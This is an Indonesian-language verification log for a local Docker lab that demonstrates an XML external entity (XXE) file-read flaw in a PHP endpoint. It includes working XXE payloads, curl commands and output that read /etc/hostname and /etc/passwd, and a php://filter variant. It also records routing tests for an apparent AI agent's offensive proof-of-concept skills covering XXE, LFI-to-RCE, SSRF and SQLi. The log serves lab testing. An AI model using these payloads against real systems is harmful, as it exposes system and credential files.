# verification.md — keluaran asli

Lab: `~/.hermes/labs/xxe-lab` (`php:8.2-apache`, port 8881), dijalankan 2026-12-19 UTC.
Endpoint `www/index.php` memakai `simplexml_load_string($xml, 'SimpleXMLElement', LIBXML_NOENT)`
— **tanpa `LIBXML_NONET`**.

## 1. Sumber kebenaran: isi berkas di dalam kontainer

```
$ docker exec xxelab-web cat /etc/hostname
b3d5c039714f
```

## 2. Payload XXE membaca `/etc/hostname` (bukti utama)

Payload `xxe-hostname.xml`:

```xml
<?xml version="1.0"?>
<!DOCTYPE order [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<order><id>&xxe;</id><item>kopi</item></order>
```

```
$ curl -s -X POST --data-binary @xxe-hostname.xml http://127.0.0.1:8881/index.php
OK
id=b3d5c039714f

item=kopi
---raw---
<?xml version="1.0"?>
<!DOCTYPE order [
<!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<order><id>b3d5c039714f
</id><item>kopi</item></order>
```

`id=` berisi isi berkas asli dan **identik** dengan langkah 1.

## 3. Kontrol negatif: XML tanpa DOCTYPE

```
$ curl -s -X POST --data-binary "<order><id>7</id><item>kopi</item></order>" http://127.0.0.1:8881/index.php
OK
id=7
item=kopi
---raw---
<?xml version="1.0"?>
<order><id>7</id><item>kopi</item></order>
```

## 4. Varian `php://filter` base64 (bukti pembacaan, bukan refleksi)

```
$ curl -s -X POST --data-binary @- http://127.0.0.1:8881/index.php   # entity: php://filter/convert.base64-encode/resource=/etc/hostname
OK
id=YjNkNWMwMzk3MTRmCg==
item=a
$ python3 -c "import base64;print(repr(base64.b64decode('YjNkNWMwMzk3MTRmCg==').decode()))"
'b3d5c039714f\n'
```

## 5. `/etc/passwd` (nilai lebih tinggi)

```
$ curl -s -X POST --data-binary @passwd.xml http://127.0.0.1:8881/index.php | head -4
OK
id=root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
```

## 6. Bukti bahwa `LIBXML_NONET` TIDAK memblokir `file://`

Endpoint `www/nonet.php` memakai `LIBXML_NOENT|LIBXML_NONET`:

```
$ curl -s -X POST --data-binary @xxe-hostname.xml http://127.0.0.1:8881/nonet.php
OK
b3d5c039714f
```

## 7. Bukti bahwa `LIBXML_NOENT` wajib (tanpa itu entitas tidak disubstitusi)

Endpoint `www/noent.php` memakai `simplexml_load_string()` polos:

```
$ curl -s -X POST --data-binary @xxe-hostname.xml http://127.0.0.1:8881/noent.php
OK
(baris kedua kosong)
```

## 8. Uji tembak routing (5 pemicu + 3 mirip)

Perintah: `hermes -z "Sebutkan HANYA nama skill: <prompt>"`, keluaran apa adanya.

```
P1 => `hx-poc-xxe-file-read`      (XML mentah, baca /etc/passwd via entity)
P2 => hx-poc-xxe-file-read        (simplexml_load_string tanpa NONET)
P3 => hx-poc-xxe-file-read        (file:// di body SOAP)
P4 => `hx-poc-xxe-file-read`      (external entity → /etc/hostname)
P5 => hx-poc-xxe-file-read        (DOMDocument + unggahan XML)
M1 => `hx-poc-lfi-ke-rce`         (LFI php://filter)
M2 => `hx-ssrf-poc`               (SSRF 169.254.169.254)
M3 => hx-poc-sqli-upload-rce      (SQLi load_file UNC)
```

Skor: **5/5 pemicu, 0/3 mirip** — lulus.

## 9. Status & pembersihan

Semua tembakan lab balas `200`. Kontainer dimatikan setelah bukti di atas tercatat:
`docker rm -f xxelab-web` (perintah lengkap di `references/lab-xxelab.md`).

